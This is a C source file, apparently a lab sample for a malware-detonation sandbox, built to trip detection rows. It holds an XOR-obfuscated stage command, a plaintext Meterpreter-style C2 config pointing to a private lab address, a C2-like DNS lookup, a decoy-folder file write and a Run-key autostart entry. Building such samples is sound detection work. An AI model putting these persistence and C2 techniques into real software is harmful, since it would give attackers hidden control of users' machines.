/*
 * service_sync_win.c - designed Windows sample for the CoreBytes reference
 * walkthrough, counterpart of samples/service_sync.c on Linux.
 *
 * LAB SAMPLE - run only inside the CoreBytes sandbox on the analysis VM.
 * All side effects (DNS query, decoy-folder write, autostart value) are
 * virtualized by the Sandboxie box when CoreBytes detonates the file.
 *
 * Layout, mirroring the Linux sample:
 *   1. C2 config as a plain named section      -> static plain-data pass
 *   2. stage command XOR-obfuscated in .rdata  -> multi-decoder pipeline
 *   3. DNS resolution of a C2-like host        -> phone-home monitor row
 *   4. write into the Documents decoy folder   -> decoy / file-create rows
 *   5. an autostart value under HKCU Run       -> persistence monitor row
 *
 * Build (MinGW-w64 cross compiler, no third-party headers):
 *   x86_64-w64-mingw32-gcc -Os -s -fno-pie \
 *       -Wl,--build-id=none,--no-insert-timestamp,--gc-sections \
 *       -ffunction-sections -fdata-sections \
 *       -o service_sync_win.exe service_sync_win.c -lshlwapi -lws2_32
 * --no-insert-timestamp removes the PE's wall-clock field, so the binary
 * is byte-identical on every rebuild - the same rule the Linux sample
 * follows with its build-id flag.
 */
#include <winsock2.h>
#include <windows.h>
#include <shlobj.h>
#include <ws2tcpip.h>
#include <stdio.h>
#include <stdlib.h>

#define KEY 0x47
#define ENC(c) ((unsigned char)(c) ^ (KEY))

/* Decoded in memory: "cmd /c start /b service-sync.exe -u tcp://...:8443" */
static const unsigned char STAGE[] = {
    ENC('c'), ENC('m'), ENC('d'), ENC(' '), ENC('/'), ENC('c'), ENC(' '),
    ENC('s'), ENC('t'), ENC('a'), ENC('r'), ENC('t'), ENC(' '), ENC('/'),
    ENC('b'), ENC(' '), ENC('s'), ENC('e'), ENC('r'), ENC('v'), ENC('i'),
    ENC('c'), ENC('e'), ENC('-'), ENC('s'), ENC('y'), ENC('n'), ENC('c'),
    ENC('.'), ENC('e'), ENC('x'), ENC('e'), ENC(' '), ENC('-'), ENC('u'),
    ENC(' '), ENC('t'), ENC('c'), ENC('p'), ENC(':'), ENC('/'), ENC('/'),
    ENC('1'), ENC('9'), ENC('2'), ENC('.'), ENC('1'), ENC('6'), ENC('8'),
    ENC('.'), ENC('5'), ENC('6'), ENC('.'), ENC('1'), ENC(':'), ENC('8'),
    ENC('4'), ENC('4'), ENC('3'),
};

/* Named, writable section so the string really lives in .data in the PE.
 * A const array is folded into .rdata by the compiler; the plain-data pass
 * still finds it there, but the .data panel is the one that mirrors the
 * Linux sample's static catch. */
static char METTLE_CONFIG[] __attribute__((section(".data"), used)) =
    "mettle -U service-sync -u tcp://192.168.56.1:8443 -d 0";

static const char *C2_HOST = "faq-sync.corebytes-lab.internal";

static void die(const char *what, int err) {
    fprintf(stderr, "FAIL %s err=%d\n", what, err);
    exit(1);
}

int main(void) {
    /* In-memory decode only: never printed, never written to disk. */
    char stage[sizeof STAGE];
    for (unsigned long i = 0; i < sizeof STAGE; i++) {
        stage[i] = (char)(STAGE[i] ^ KEY);
    }

    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
        die("WSAStartup", WSAGetLastError());
    }

    /* 1. Phone-home attempt: the walled detonate box blocks the lookup,
     *    but Sysmon event 22 still carries it into the evidence stream. */
    struct addrinfo hints = {0};
    struct addrinfo *out = NULL;
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;
    int rc = getaddrinfo(C2_HOST, "8443", &hints, &out);
    fprintf(stderr, "connect %s:8443: %s\n", C2_HOST,
            rc == 0 ? "resolved" : gai_strerrorA(rc));
    if (rc == 0) {
        freeaddrinfo(out);
    }
    WSACleanup();

    /* 2. Decoy-folder write: a normal program has no reason to create a
     *    payroll file in Documents; the planted decoys make that static
     *    truth, whatever the file content is. */
    char docs[MAX_PATH];
    if (SHGetFolderPathA(NULL, CSIDL_PERSONAL, NULL, 0, docs) != S_OK) {
        die("shell-folder", (int)GetLastError());
    }
    /* CSIDL_PERSONAL already IS Documents; the boxed profile view puts
     * the planted decoy at user\current\Documents\invoice_2026_Q4.docx. */
    lstrcatA(docs, "\\invoice_2026_Q4.docx");
    HANDLE h = CreateFileA(docs, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                           FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) {
        die("create-decoy", (int)GetLastError());
    }
    const char body[] = "corebytes reference sample - decoy folder write\n";
    DWORD written = 0;
    WriteFile(h, body, (DWORD)(sizeof body - 1), &written, NULL);
    CloseHandle(h);
    printf("OK wrote %s\n", docs);

    /* 3. Autostart: the Run-key row catches the registry write itself.
     *    Inside the box the value lands in the virtualized HKU hive. */
    char self[MAX_PATH];
    GetModuleFileNameA(NULL, self, MAX_PATH);
    HKEY key = NULL;
    DWORD disp = 0;
    LONG lr = RegCreateKeyExA(HKEY_CURRENT_USER,
        "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, NULL, 0,
        KEY_SET_VALUE, NULL, &key, &disp);
    if (lr != ERROR_SUCCESS) {
        die("reg-open", (int)lr);
    }
    lr = RegSetValueExA(key, "CorebytesServiceSync", 0, REG_SZ,
                        (const BYTE *)self, (DWORD)lstrlenA(self) + 1);
    RegCloseKey(key);
    if (lr != ERROR_SUCCESS) {
        die("reg-set", (int)lr);
    }
    printf("OK Run key -> %s\n", self);
    return 0;
}
